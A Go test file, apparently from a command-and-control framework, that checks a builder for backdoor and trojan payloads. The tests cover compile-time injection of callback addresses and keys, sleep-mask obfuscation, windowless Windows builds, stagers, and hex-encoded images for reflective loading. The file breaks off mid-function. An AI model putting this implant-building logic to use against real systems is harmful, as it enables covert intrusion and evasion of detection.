package main

import (
	"context"
	"crypto/sha256"
	"debug/pe"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	pb "xuantong/sdk/proto"
	"xuantong/sdk/routes"
	"xuantong/sdk/workersdk"
)

// testBeaconSrc 返回后门源码树路径，供需要真实编译的集成用例使用。
//
// 源码树随本仓库提交（beacons/beacon-tcp，含它 replace 的 tcpproto 模块），
// 因此缺省就能跑全量；可用 XT_BEACON_SRC 指向任意 checkout 覆盖，不存在时
// 跳过对应用例，让纯本地的解析/状态测试仍然可跑。
func testBeaconSrc(t *testing.T) string {
	t.Helper()
	dir := strings.TrimSpace(os.Getenv("XT_BEACON_SRC"))
	if dir == "" {
		dir = filepath.Join("beacons", "beacon-tcp")
	}
	if info, err := os.Stat(dir); err != nil || !info.IsDir() {
		t.Skipf("后门源码树不在 %s（可用 XT_BEACON_SRC 指定），跳过编译集成用例", dir)
	}
	return dir
}

// TestBuilderMenuShape 校验：菜单五段齐全、版本正确、能通过 SDK 的自检；
// 工具链不可用时**不整体失败**，而是全禁用 + 可读原因。
func TestBuilderMenuShape(t *testing.T) {
	dir := t.TempDir()
	led := newLedger()
	svc := &service{led: led, sdkConfigPath: filepath.Join(dir, "listener_sdk.json")}
	impl := &lateralService{service: svc}

	// 没配源码树：菜单应当「不可用 + 有原因」，而不是报错。
	svc.builder = newPayloadBuilder(builderConfig{}, "00", "127.0.0.1:27901")
	rsp, err := impl.GetBuilderMenu(context.Background(), &pb.BuilderMenuReq{Os: "linux", Arch: "amd64"})
	if err != nil {
		t.Fatalf("取菜单失败：%v", err)
	}
	if !rsp.GetOk() {
		t.Fatalf("取菜单应当成功（不可用也要返回菜单）：%+v", rsp)
	}
	menu := rsp.GetMenu()
	if err := workersdk.ValidateBuilderMenu(menu); err != nil {
		t.Fatalf("菜单不合规：%v", err)
	}
	if menu.GetAvailable() {
		t.Fatal("没有源码树时菜单应当不可用")
	}
	if menu.GetTargetOs().GetDisabledReason() == "" {
		t.Fatal("不可用时必须给出原因")
	}

	// 配了源码树（真实存在）：菜单应当可用。
	svc.builder = newPayloadBuilder(builderConfig{BeaconSrc: testBeaconSrc(t)}, "00", "127.0.0.1:27901")
	rsp, err = impl.GetBuilderMenu(context.Background(), &pb.BuilderMenuReq{Os: "linux", Arch: "amd64"})
	if err != nil {
		t.Fatalf("取菜单失败：%v", err)
	}
	menu = rsp.GetMenu()
	if err := workersdk.ValidateBuilderMenu(menu); err != nil {
		t.Fatalf("菜单不合规：%v", err)
	}
	if !menu.GetAvailable() {
		t.Fatalf("菜单应当可用：%+v", menu)
	}
}

// TestGeneratePayloadRejectsUnknownKeys 守护：payload / os / arch / 编译选项
// 必须在菜单内，未知值一律拒绝且不产生产物。
func TestGeneratePayloadRejectsUnknownKeys(t *testing.T) {
	dir := t.TempDir()
	led := newLedger()
	svc := &service{led: led, sdkConfigPath: filepath.Join(dir, "listener_sdk.json")}
	impl := &lateralService{service: svc}
	svc.builder = newPayloadBuilder(builderConfig{BeaconSrc: "beacons/beacon-tcp"}, "00", "127.0.0.1:27901")
	ctx := context.Background()

	base := func() *pb.GeneratePayloadReq {
		return &pb.GeneratePayloadReq{
			Payload:    payloadTrojan,
			Os:         "linux",
			Arch:       "amd64",
			Fileworker: "file-1",
			PushGrants: &pb.ArtifactPushGrants{
				BeaconAddr:       "127.0.0.1:27001",
				TrojanCredential: strings.Repeat("ab", 16),
			},
		}
	}
	// 未知的 payload。
	req := base()
	req.Payload = "no-such-payload"
	rsp, err := impl.GeneratePayload(ctx, req)
	if err != nil {
		t.Fatalf("gRPC error 应当为 nil：%v", err)
	}
	if rsp.GetOk() {
		t.Fatal("未知 payload 应当被拒绝")
	}
	// 未知的编译选项。
	req = base()
	req.CompileOptions = []string{"no-such-option"}
	rsp, _ = impl.GeneratePayload(ctx, req)
	if rsp.GetOk() {
		t.Fatal("未知编译选项应当被拒绝")
	}
	// 缺推送凭据：不得回退到本地留存。
	req = base()
	req.PushGrants = nil
	rsp, _ = impl.GeneratePayload(ctx, req)
	if rsp.GetOk() {
		t.Fatal("缺推送凭据应当被拒绝")
	}
	if rsp.GetObjectKey() != "" {
		t.Fatal("被拒绝的生成不应当返回对象 key")
	}
}

// TestCompileLeafInjectsLinkConfig 守护：叶子载荷里必须带上 per-link link_key
// 与链路参数（编译期注入，载荷落到目标机后不依赖旁置配置）。
func TestCompileLeafInjectsLinkConfig(t *testing.T) {
	beaconDir := testBeaconSrc(t)
	work := t.TempDir()
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: beaconDir,
		WorkDir:   work,
	}, strings.Repeat("ab", 32), "127.0.0.1:27901")

	linkID := testLinkID
	linkKey := strings.Repeat("cd", 32)
	leaf := &leafConfig{
		PSK: strings.Repeat("ef", 32),
		Lateral: leafLateralConfig{
			Role:      "leaf",
			LinkID:    linkID,
			LinkKey:   linkKey,
			Transport: "tcp",
			Direction: "bind",
			Address:   "127.0.0.1:45500",
		},
	}
	built, err := b.compile(context.Background(), "linux", "amd64", nil, leaf)
	if err != nil {
		t.Fatalf("编译叶子失败：%v", err)
	}
	defer os.RemoveAll(built.dir)

	if built.sizeBytes <= 0 || built.sha256 == "" {
		t.Fatalf("编译产物元数据不对：%+v", built)
	}
	raw, err := os.ReadFile(built.path)
	if err != nil {
		t.Fatalf("读取编译产物失败：%v", err)
	}
	// 注入的配置（base64）应当在二进制里。
	blob, _ := json.Marshal(leaf)
	if !strings.Contains(string(raw), base64.StdEncoding.EncodeToString(blob)) {
		t.Fatal("编译产物里没有注入的链路配置")
	}
}

// TestCompileTrojanCarriesListenerAddr 守护：常规后门（trojan）的注入配置里
// 必须带 listener_addr。
//
// 注入的配置**优先于**配置文件，缺了 listener_addr 的后门启动即退出（报
// "listener_addr 不能为空"）——一个生成出来就跑不起来的载荷比生成失败更糟。
func TestCompileTrojanCarriesListenerAddr(t *testing.T) {
	beaconDir := testBeaconSrc(t)
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: beaconDir,
		WorkDir:   t.TempDir(),
	}, strings.Repeat("ab", 32), "10.0.0.9:27901")

	built, err := b.compile(context.Background(), "linux", "amd64", nil, &leafConfig{
		PSK:          strings.Repeat("ef", 32),
		ListenerAddr: "10.0.0.9:27901",
	})
	if err != nil {
		t.Fatalf("编译失败：%v", err)
	}
	defer os.RemoveAll(built.dir)

	raw, err := os.ReadFile(built.path)
	if err != nil {
		t.Fatalf("读取产物失败：%v", err)
	}
	blob, _ := json.Marshal(&leafConfig{PSK: strings.Repeat("ef", 32), ListenerAddr: "10.0.0.9:27901"})
	encoded := base64.StdEncoding.EncodeToString(blob)
	if !strings.Contains(string(raw), encoded) {
		t.Fatal("编译产物里没有注入的配置")
	}
	// 反解回 JSON，确认形状与后门模块的 config 结构对得上。
	var decoded map[string]any
	if err := json.Unmarshal(mustDecodeBase64(t, encoded), &decoded); err != nil {
		t.Fatalf("注入的配置不是合法 JSON：%v", err)
	}
	if decoded["listener_addr"] != "10.0.0.9:27901" {
		t.Fatalf("注入配置缺少 listener_addr：%v", decoded)
	}
}

// mustDecodeBase64 解 base64（测试辅助）。
func mustDecodeBase64(t *testing.T, s string) []byte {
	t.Helper()
	b, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		t.Fatalf("base64 解码失败：%v", err)
	}
	return b
}

// testFileMetaJSON 构造一份文件节点 meta_json（含 7 条数据面路由）。
func testFileMetaJSON(t *testing.T, routeList []string) string {
	t.Helper()
	meta := workersdk.FileMeta{
		APIAddr:          "127.0.0.1:27002",
		PublicAddrAPI:    "192.168.178.155:27002",
		PublicAddrBeacon: "192.168.178.155:27003",
		Routes:           routeList,
	}
	raw, err := json.Marshal(meta)
	if err != nil {
		t.Fatalf("序列化 FileMeta 失败：%v", err)
	}
	return string(raw)
}

// TestFileNodeConfigFromMeta 守护 file_node 路由提取：按下标 1/2 取插件拉取与
// 文件回传路由；缺路由/非法 meta_json 必须报错，不能生成降级载荷。
func TestFileNodeConfigFromMeta(t *testing.T) {
	routeList := []string{
		"/pre/r0-pull", "/pre/r1-plugin", "/pre/r2-push",
		"/pre/r3-http-pull", "/pre/r4-http-push", "/pre/r5-stage", "/pre/r6",
	}
	fn, err := fileNodeConfigFromMeta(testFileMetaJSON(t, routeList))
	if err != nil {
		t.Fatalf("解析合法 meta_json 失败：%v", err)
	}
	if fn.PluginRoute != routeList[routes.IdxPluginPull] {
		t.Fatalf("plugin_route 取错下标：want=%q got=%q", routeList[routes.IdxPluginPull], fn.PluginRoute)
	}
	if fn.PushRoute != routeList[routes.IdxPush] {
		t.Fatalf("push_route 取错下标：want=%q got=%q", routeList[routes.IdxPush], fn.PushRoute)
	}

	// 路由两侧空白应当被清理（与后门侧 TrimSpace 口径一致）。
	padded := append([]string(nil), routeList...)
	padded[routes.IdxPluginPull] = "  " + routeList[routes.IdxPluginPull] + "  "
	fn, err = fileNodeConfigFromMeta(testFileMetaJSON(t, padded))
	if err != nil || fn.PluginRoute != routeList[routes.IdxPluginPull] {
		t.Fatalf("路由空白未被清理：%+v err=%v", fn, err)
	}

	badCases := []struct {
		name string
		raw  string
		want string
	}{
		{"非法 JSON", "{not-json", "meta_json 非法"},
		{"路由不足", testFileMetaJSON(t, routeList[:2]), "路由不足"},
		{"插件路由为空", testFileMetaJSON(t, []string{"/p/r0", "", "/p/r2"}), "插件拉取路由"},
		{"回传路由为空", testFileMetaJSON(t, []string{"/p/r0", "/p/r1", " "}), "文件回传路由"},
	}
	for _, c := range badCases {
		if _, err := fileNodeConfigFromMeta(c.raw); err == nil || !strings.Contains(err.Error(), c.want) {
			t.Fatalf("%s：应报含 %q 的错误，实际 %v", c.name, c.want, err)
		}
	}
}

// TestBuildLeafConfig 守护生成配置的完整性与默认值：file_node 路由、sleep/
// jitter/启动延迟/睡眠混淆默认值必须与手工 beacon.json 对齐。
func TestBuildLeafConfig(t *testing.T) {
	routeList := []string{
		"/pre/r0-pull", "/pre/r1-plugin", "/pre/r2-push",
		"/pre/r3-http-pull", "/pre/r4-http-push", "/pre/r5-stage", "/pre/r6",
	}
	metaJSON := testFileMetaJSON(t, routeList)
	base := leafConfig{
		PSK:          strings.Repeat("ab", 32),
		ListenerAddr: "10.0.0.9:27901",
	}
	cfg, err := buildLeafConfig(base, metaJSON, true)
	if err != nil {
		t.Fatalf("组装生成配置失败：%v", err)
	}
	if cfg.SleepSeconds != builderDefaultSleepSeconds ||
		cfg.JitterPercent != builderDefaultJitterPercent ||
		cfg.StartupDelaySeconds != builderDefaultStartupDelaySeconds ||
		cfg.SleepMaskHeap != builderDefaultSleepMaskHeap {
		t.Fatalf("默认运行参数不完整：%+v", cfg)
	}
	if cfg.FileNode.PluginRoute != routeList[routes.IdxPluginPull] ||
		cfg.FileNode.PushRoute != routeList[routes.IdxPush] {
		t.Fatalf("file_node 路由未注入：%+v", cfg.FileNode)
	}
	// 显式值必须保留（不能被默认值覆盖）。
	custom := base
	custom.SleepSeconds = 9
	custom.JitterPercent = 7
	custom.StartupDelaySeconds = 11
	custom.SleepMaskHeap = "needles"
	cfg, err = buildLeafConfig(custom, metaJSON, true)
	if err != nil {
		t.Fatalf("组装显式配置失败：%v", err)
	}
	if cfg.SleepSeconds != 9 || cfg.JitterPercent != 7 || cfg.StartupDelaySeconds != 11 || cfg.SleepMaskHeap != "needles" {
		t.Fatalf("显式配置被默认值覆盖：%+v", cfg)
	}

	// 需要文件面路由的载荷：缺 meta_json / 非法 meta_json 都必须拒绝。
	if _, err := buildLeafConfig(base, "", true); err == nil || !strings.Contains(err.Error(), "file_meta_json") {
		t.Fatalf("缺 file_meta_json 应当拒绝：%v", err)
	}
	if _, err := buildLeafConfig(base, "{bad", true); err == nil {
		t.Fatal("非法 file_meta_json 应当拒绝")
	}
	// stager 等不接文件面的路径：无路由也允许生成，但默认运行参数仍要补齐。
	cfg, err = buildLeafConfig(base, "", false)
	if err != nil {
		t.Fatalf("不要求文件路由时不应失败：%v", err)
	}
	if cfg.FileNode.PluginRoute != "" || cfg.FileNode.PushRoute != "" {
		t.Fatalf("无 meta_json 时不应凭空产生 file_node 路由：%+v", cfg.FileNode)
	}
	if cfg.JitterPercent != builderDefaultJitterPercent {
		t.Fatalf("stager 配置也应带默认 jitter：%+v", cfg)
	}
}

// 1.9.2 起生成载荷默认开启睡眠混淆，可用 lateral.builder.disable_sleep_mask 显式关闭。
func TestPayloadBuilderSleepMaskDefault(t *testing.T) {
	if newPayloadBuilder(builderConfig{}, "00", "127.0.0.1:1").disableSleepMask() {
		t.Fatal("默认应开启生成载荷的睡眠混淆")
	}
	if !newPayloadBuilder(builderConfig{DisableSleepMask: true}, "00", "127.0.0.1:1").disableSleepMask() {
		t.Fatal("disable_sleep_mask=true 时应关闭生成载荷的睡眠混淆")
	}
}

// TestGorootOfResolvesSymlink 守护 GOROOT 推导：工具链常被装成
// <root>/bin/go 的软链（/usr/local/bin/go → /usr/local/go/bin/go），
// 不解析软链会把 GOROOT 算错，编译时所有标准库都报 "not in GOROOT"。
func TestGorootOfResolvesSymlink(t *testing.T) {
	root := t.TempDir()
	realBin := filepath.Join(root, "go", "bin")
	if err := os.MkdirAll(realBin, 0o755); err != nil {
		t.Fatal(err)
	}
	realGo := filepath.Join(realBin, "go")
	if err := os.WriteFile(realGo, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	// 直接路径：<root>/go/bin/go → <root>/go。
	if got := gorootOf(realGo); got != filepath.Join(root, "go") {
		t.Fatalf("GOROOT 推导不符：want=%q got=%q", filepath.Join(root, "go"), got)
	}
	// 软链路径：<root>/bin/go → <root>/go/bin/go 必须推导到 <root>/go，
	// 而不是软链所在的 <root>。
	linkDir := filepath.Join(root, "bin")
	if err := os.MkdirAll(linkDir, 0o755); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(linkDir, "go")
	if err := os.Symlink(realGo, link); err != nil {
		// Windows 上创建符号链接需要特权；这是平台能力限制，不是产品缺陷。
		t.Skipf("当前环境不支持创建符号链接，跳过软链用例：%v", err)
	}
	if got := gorootOf(link); got != filepath.Join(root, "go") {
		t.Fatalf("软链的 GOROOT 推导未解析符号链接：want=%q got=%q",
			filepath.Join(root, "go"), got)
	}
}

// TestBuildStagerPayloadCompilesWindows 校验 payload 下载服务的载荷真的能编出来：
// windows/amd64 PE，且产物元数据（文件名 / 大小 / sha256）自洽。
func TestBuildStagerPayloadCompilesWindows(t *testing.T) {
	b := newPayloadBuilder(
		builderConfig{BeaconSrc: testBeaconSrc(t)},
		strings.Repeat("ab", 32),
		"203.0.113.10:27010",
	)
	payload, err := b.buildStagerPayload(context.Background())
	if err != nil {
		t.Fatalf("编译下载服务载荷失败：%v", err)
	}
	if len(payload.data) < 1024 || payload.data[0] != 'M' || payload.data[1] != 'Z' {
		t.Fatalf("产物不是 PE：len=%d", len(payload.data))
	}
	if payload.filename != "xt-beacon-windows-amd64.exe" {
		t.Fatalf("产物文件名不符：%q", payload.filename)
	}
	if payload.sizeBytes != int64(len(payload.data)) || payload.sha256 == "" {
		t.Fatalf("产物元数据不自洽：%+v", payload)
	}
}

// TestBuildStagerPayloadRequiresListenerAddr 校验没有回连地址时明确报错
// （载荷编出来也连不上，不如在编译前就说清楚）。
func TestBuildStagerPayloadRequiresListenerAddr(t *testing.T) {
	b := newPayloadBuilder(builderConfig{BeaconSrc: testBeaconSrc(t)}, "00", "")
	if _, err := b.buildStagerPayload(context.Background()); err == nil ||
		!strings.Contains(err.Error(), "public_addr") {
		t.Fatalf("缺少回连地址时应当报错：%v", err)
	}
}

// TestCompileEnvFillsMissingSystemdDirs 守护 systemd 缺省环境下的编译：
// 服务单元不透传 HOME / XDG_CACHE_HOME，Go 工具链会因找不到 build cache 直接
// 失败（实机踩到）。compileEnv 必须给 GOCACHE / GOPATH / HOME 补上工作目录内
// 的可写路径。
func TestCompileEnvFillsMissingSystemdDirs(t *testing.T) {
	work := t.TempDir()
	b := newPayloadBuilder(builderConfig{BeaconSrc: "beacons/beacon-tcp", WorkDir: work}, "00", "")
	t.Setenv("GOCACHE", "")
	t.Setenv("GOPATH", "")
	t.Setenv("HOME", "")
	t.Setenv("XDG_CACHE_HOME", "")

	env := b.compileEnv()
	if got, want := envLast(env, "GOCACHE"), filepath.Join(work, "gocache"); got != want {
		t.Fatalf("GOCACHE 未补到工作目录：want=%q got=%q", want, got)
	}
	if got, want := envLast(env, "GOPATH"), filepath.Join(work, "gopath"); got != want {
		t.Fatalf("GOPATH 未补到工作目录：want=%q got=%q", want, got)
	}
	if got, want := envLast(env, "HOME"), filepath.Join(work, "home"); got != want {
		t.Fatalf("HOME 未补到工作目录：want=%q got=%q", want, got)
	}
	if got := envLast(env, "XDG_CACHE_HOME"); !strings.HasPrefix(got, filepath.Join(work, "home")) {
		t.Fatalf("XDG_CACHE_HOME 未补到工作目录：%q", got)
	}
}

// TestCompileEnvKeepsExplicitDirs 校验显式配置不被覆盖。
func TestCompileEnvKeepsExplicitDirs(t *testing.T) {
	b := newPayloadBuilder(builderConfig{BeaconSrc: "beacons/beacon-tcp", WorkDir: t.TempDir()}, "00", "")
	t.Setenv("GOCACHE", "/custom/cache")
	t.Setenv("GOPATH", "/custom/gopath")
	t.Setenv("HOME", "/custom/home")
	t.Setenv("XDG_CACHE_HOME", "")

	env := b.compileEnv()
	if got := envLast(env, "GOCACHE"); got != "/custom/cache" {
		t.Fatalf("显式 GOCACHE 被覆盖：%q", got)
	}
	if got := envLast(env, "GOPATH"); got != "/custom/gopath" {
		t.Fatalf("显式 GOPATH 被覆盖：%q", got)
	}
	if got := envLast(env, "HOME"); got != "/custom/home" {
		t.Fatalf("显式 HOME 被覆盖：%q", got)
	}
	if got := envLast(env, "XDG_CACHE_HOME"); got != "" {
		t.Fatalf("HOME 已存在时不应再补 XDG_CACHE_HOME：%q", got)
	}
}

// envLast 返回环境变量切片里某个键最后一次出现的值（exec 以最后一次为准）。
func envLast(env []string, key string) string {
	prefix := key + "="
	value := ""
	for _, kv := range env {
		if strings.HasPrefix(kv, prefix) {
			value = strings.TrimPrefix(kv, prefix)
		}
	}
	return value
}

// findPayloadOption 在载荷生成段里按 value 找选项（含被禁用的）。
func findPayloadOption(section *pb.BuilderSection, value string) *pb.BuilderOption {
	if section == nil {
		return nil
	}
	for _, opt := range section.GetOptions() {
		if opt.GetValue() == value {
			return opt
		}
	}
	return nil
}

// TestBuilderMenuShellcodeOption 校验注入/克隆载荷（windows_shellcode）的菜单口径：
// windows/amd64 与 windows/386（x64/x86）目标可用；非 Windows 与 arm64 等其它
// 目标置灰且给出可读原因。
func TestBuilderMenuShellcodeOption(t *testing.T) {
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t),
		WorkDir:   t.TempDir(),
	}, strings.Repeat("ab", 32), "10.0.0.9:27901")

	// windows/amd64 与 windows/386 都必须启用，且 Help 写明两种目标架构。
	for _, arch := range []string{"amd64", "386"} {
		menu, err := b.menu("windows", arch)
		if err != nil {
			t.Fatalf("取 windows/%s 菜单失败：%v", arch, err)
		}
		if err := workersdk.ValidateBuilderMenu(menu); err != nil {
			t.Fatalf("windows/%s 菜单不合规：%v", arch, err)
		}
		opt := findPayloadOption(menu.GetPayloadGeneration(), payloadWindowsShellcode)
		if opt == nil {
			t.Fatalf("windows/%s 菜单里没有 %s 选项", arch, payloadWindowsShellcode)
		}
		if !opt.GetEnabled() {
			t.Fatalf("windows/%s 目标必须启用注入载荷：%+v（原因：%s）", arch, opt, opt.GetDisabledReason())
		}
		if opt.GetDisabledReason() != "" {
			t.Fatalf("已启用的 windows/%s 注入载荷不应带 disabled_reason：%q", arch, opt.GetDisabledReason())
		}
		if !strings.Contains(opt.GetHelp(), "windows/amd64") || !strings.Contains(opt.GetHelp(), "windows/386") {
			t.Fatalf("windows/%s 注入载荷 Help 应说明 x64/x86 两种目标：%q", arch, opt.GetHelp())
		}
	}

	// 非 Windows 与 Windows/arm64 目标必须置灰，并给出说明支持范围的 reason。
	for _, c := range []struct{ os, arch string }{
		{"linux", "amd64"},
		{"linux", "386"},
		{"windows", "arm64"},
	} {
		menu, err := b.menu(c.os, c.arch)
		if err != nil {
			t.Fatalf("取 %s/%s 菜单失败：%v", c.os, c.arch, err)
		}
		if err := workersdk.ValidateBuilderMenu(menu); err != nil {
			t.Fatalf("%s/%s 菜单不合规：%v", c.os, c.arch, err)
		}
		opt := findPayloadOption(menu.GetPayloadGeneration(), payloadWindowsShellcode)
		if opt == nil {
			t.Fatalf("%s/%s 菜单里没有 %s 选项", c.os, c.arch, payloadWindowsShellcode)
		}
		if opt.GetEnabled() {
			t.Fatalf("%s/%s 目标不应启用注入载荷", c.os, c.arch)
		}
		if opt.GetDisabledReason() == "" {
			t.Fatalf("%s/%s 置灰的选项必须给出可读原因", c.os, c.arch)
		}
		if !strings.Contains(opt.GetDisabledReason(), "windows/amd64") ||
			!strings.Contains(opt.GetDisabledReason(), "windows/386") {
			t.Fatalf("%s/%s 的 disabled_reason 应说明支持范围（windows/amd64 与 windows/386）：%q",
				c.os, c.arch, opt.GetDisabledReason())
		}
	}
}

// TestGenerateWindowsShellcodeRejects 校验注入载荷生成在编译前的前置校验：
// 目标平台不符、缺常驻推送凭据、缺回连地址都必须直接拒绝（不产生编译产物）。
func TestGenerateWindowsShellcodeRejects(t *testing.T) {
	dir := t.TempDir()
	led := newLedger()
	svc := &service{led: led, sdkConfigPath: filepath.Join(dir, "listener_sdk.json")}
	impl := &lateralService{service: svc}
	ctx := context.Background()

	base := func() *pb.GeneratePayloadReq {
		return &pb.GeneratePayloadReq{
			Payload: payloadWindowsShellcode, Os: "windows", Arch: "amd64",
			Fileworker: "file-1",
			PushGrants: &pb.ArtifactPushGrants{
				BeaconAddr:          "127.0.0.1:27001",
				TrojanCredential:    strings.Repeat("ab", 16),
				ShellcodeCredential: strings.Repeat("cd", 16),
			},
		}
	}

	// 目标平台不符：载荷菜单项在 linux 上不可用，应在菜单校验阶段被拒。
	svc.builder = newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t), WorkDir: t.TempDir(),
	}, strings.Repeat("ab", 32), "10.0.0.9:27901")
	req := base()
	req.Os = "linux"
	rsp, err := impl.GeneratePayload(ctx, req)
	if err != nil {
		t.Fatalf("gRPC error 应当为 nil：%v", err)
	}
	if rsp.GetOk() {
		t.Fatal("linux 目标不应生成 windows 注入载荷")
	}
	if !strings.Contains(rsp.GetMessage(), payloadWindowsShellcode) {
		t.Fatalf("拒绝原因应指明载荷类型：%q", rsp.GetMessage())
	}

	// 不支持的 Windows 架构（arm64）：菜单项置灰，同样在菜单校验阶段被拒。
	req = base()
	req.Arch = "arm64"
	rsp, _ = impl.GeneratePayload(ctx, req)
	if rsp.GetOk() {
		t.Fatal("windows/arm64 目标不应生成注入载荷")
	}
	if !strings.Contains(rsp.GetMessage(), payloadWindowsShellcode) {
		t.Fatalf("拒绝原因应指明载荷类型：%q", rsp.GetMessage())
	}

	// 缺常驻推送凭据：注入依赖那一份对象，必须拒绝。
	req = base()
	req.PushGrants.ShellcodeCredential = ""
	rsp, _ = impl.GeneratePayload(ctx, req)
	if rsp.GetOk() {
		t.Fatal("缺 shellcode 推送凭据应当被拒绝")
	}
	if !strings.Contains(rsp.GetMessage(), "shellcode_credential") {
		t.Fatalf("拒绝原因应指明缺少的凭据：%q", rsp.GetMessage())
	}

	// windows/386 目标必须通过菜单与目标校验，走到后续凭据检查（证明 386 未被
	// 误判为不支持）；此时缺凭据，拒绝原因应是 shellcode_credential 而不是载荷类型。
	req = base()
	req.Arch = "386"
	req.PushGrants.ShellcodeCredential = ""
	rsp, _ = impl.GeneratePayload(ctx, req)
	if rsp.GetOk() {
		t.Fatal("windows/386 缺 shellcode 推送凭据同样应当被拒绝")
	}
	if !strings.Contains(rsp.GetMessage(), "shellcode_credential") {
		t.Fatalf("windows/386 应通过目标校验并报告缺凭据，实际：%q", rsp.GetMessage())
	}

	// 缺回连地址：注入实例连不上监听器，编译前就该拒绝。
	svc.builder = newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t), WorkDir: t.TempDir(),
	}, strings.Repeat("ab", 32), "")
	rsp, _ = impl.GeneratePayload(ctx, base())
	if rsp.GetOk() {
		t.Fatal("缺回连地址应当被拒绝")
	}
	if !strings.Contains(rsp.GetMessage(), "public_addr") {
		t.Fatalf("拒绝原因应指明回连地址：%q", rsp.GetMessage())
	}

	// 缺 file_meta_json：注入载荷里没有 file_node 路由，插件/文件面会不可用，
	// 必须在生成阶段拒绝（不能产出“能上线但插件不可用”的载荷）。
	svc.builder = newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t), WorkDir: t.TempDir(),
	}, strings.Repeat("ab", 32), "10.0.0.9:27901")
	rsp, _ = impl.GeneratePayload(ctx, base())
	if rsp.GetOk() {
		t.Fatal("缺 file_meta_json 应当被拒绝")
	}
	if !strings.Contains(rsp.GetMessage(), "file_meta_json") {
		t.Fatalf("拒绝原因应指明 file_meta_json：%q", rsp.GetMessage())
	}

	// windows/386 同样应通过目标/凭据校验，在缺 file_meta_json 时被拒（证明 386
	// 不会在编译前被误判；真正编译链路见 TestBuildWindowsShellcodeProducesHex/386）。
	req = base()
	req.Arch = "386"
	rsp, _ = impl.GeneratePayload(ctx, req)
	if rsp.GetOk() {
		t.Fatal("windows/386 缺 file_meta_json 应当被拒绝")
	}
	if !strings.Contains(rsp.GetMessage(), "file_meta_json") {
		t.Fatalf("windows/386 应通过目标校验并报告缺 file_meta_json，实际：%q", rsp.GetMessage())
	}

	// generateWindowsShellcode 自身也校验目标平台（防绕过菜单直接调用）：
	// 不支持的架构给出支持范围；windows/386 通过架构校验后走到回连地址检查。
	svc.builder = newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t), WorkDir: t.TempDir(),
	}, strings.Repeat("ab", 32), "")
	for _, arch := range []string{"arm64", "mips"} {
		direct, derr := svc.generateWindowsShellcode(ctx, &pb.GeneratePayloadReq{
			Payload: payloadWindowsShellcode, Os: "windows", Arch: arch,
		}, &pb.GeneratePayloadRsp{})
		if derr != nil {
			t.Fatalf("gRPC error 应当为 nil：%v", derr)
		}
		if direct.GetOk() || !strings.Contains(direct.GetMessage(), "windows/amd64") ||
			!strings.Contains(direct.GetMessage(), "windows/386") {
			t.Fatalf("arch=%s 应被目标校验拒绝并说明支持范围：%+v", arch, direct)
		}
	}
	direct, derr := svc.generateWindowsShellcode(ctx, &pb.GeneratePayloadReq{
		Payload: payloadWindowsShellcode, Os: "windows", Arch: "386",
	}, &pb.GeneratePayloadRsp{})
	if derr != nil {
		t.Fatalf("gRPC error 应当为 nil：%v", derr)
	}
	if direct.GetOk() || !strings.Contains(direct.GetMessage(), "public_addr") {
		t.Fatalf("windows/386 应通过架构校验并报告缺回连地址：%+v", direct)
	}
}

// TestShellcodeMetaExtra 校验注入载荷推送元数据的架构段跟随实际 targetArch
// （平台口径 operator|arch|beacon_id；386 载荷不能标成 amd64）。
func TestShellcodeMetaExtra(t *testing.T) {
	cases := []struct {
		operator string
		arch     string
		beaconID string
		want     string
	}{
		{"alice", "amd64", "abc123", "alice|amd64|abc123"},
		{"alice", "386", "abc123", "alice|386|abc123"},
		{" alice ", "386", "abc123", "alice|386|abc123"},
		{"", "386", "abc123", "|386|abc123"},
	}
	for _, c := range cases {
		if got := shellcodeMetaExtra(c.operator, c.arch, c.beaconID); got != c.want {
			t.Errorf("shellcodeMetaExtra(%q, %q, %q)=%q，期望 %q",
				c.operator, c.arch, c.beaconID, got, c.want)
		}
	}
}

// TestBuildWindowsShellcodeProducesHex 校验注入载荷的真实生成链路：
// 分别编译 windows/amd64 与 windows/386 后门（内嵌回连地址/PSK/独立 beacon_id）→
// 整份 PE 映像转 hex 文本（后门取件时按 sha256 校验、解码后按 PE 反射加载的就是
// 这份数据），并校验产物是目标架构 PE（x64=PE32+ / x86=PE32，386 不能误编成 amd64）。
//
// 需要后门源码树与 Go 工具链，缺一即跳过；-short 模式也跳过（真实编译较慢）。
func TestBuildWindowsShellcodeProducesHex(t *testing.T) {
	if testing.Short() {
		t.Skip("-short 模式跳过真实编译/转换用例")
	}
	b := newPayloadBuilder(builderConfig{
		BeaconSrc: testBeaconSrc(t),
		WorkDir:   t.TempDir(),
	}, strings.Repeat("ab", 32), "10.0.0.9:27901")
	beaconID := strings.Repeat("12", 16)
	routeList := []string{
		"/pre/r0-pull", "/pre/r1-plugin", "/pre/r2-push",
		"/pre/r3-http-pull", "/pre/r4-http-push", "/pre/r5-stage", "/pre/r6",
	}
	leaf, err := buildLeafConfig(leafConfig{
		PSK:          strings.Repeat("ef", 32),
		ListenerAddr: "10.0.0.9:27901",
		BeaconID:     beaconID,
	}, testFileMetaJSON(t, routeList), true)
	if err != nil {
		t.Fatalf("组装注入载荷配置失败：%v", err)
	}

	for _, c := range []struct {
		arch    string
		machine uint16
	}{
		{"amd64", pe.IMAGE_FILE_MACHINE_AMD64},
		{"386", pe.IMAGE_FILE_MACHINE_I386},
	} {
		t.Run(c.arch, func(t *testing.T) {
			built, err := b.compile(context.Background(), "windows", c.arch, []string{compileTrimpath}, leaf)
			if err != nil {
				t.Fatalf("编译 windows/%s 后门失败：%v", c.arch, err)
			}
			defer os.RemoveAll(built.dir)
			if built.filename != "xt-beacon-windows-"+c.arch+".exe" {
				t.Fatalf("产物文件名不符：%q", built.filename)
			}
			// 386 与 amd64 一样默认 GUI 子系统（无黑窗）；可选头类型由 debug/pe 区分。
			if sub := peSubsystem(t, built.path); sub != peSubsystemWindowsGUI {
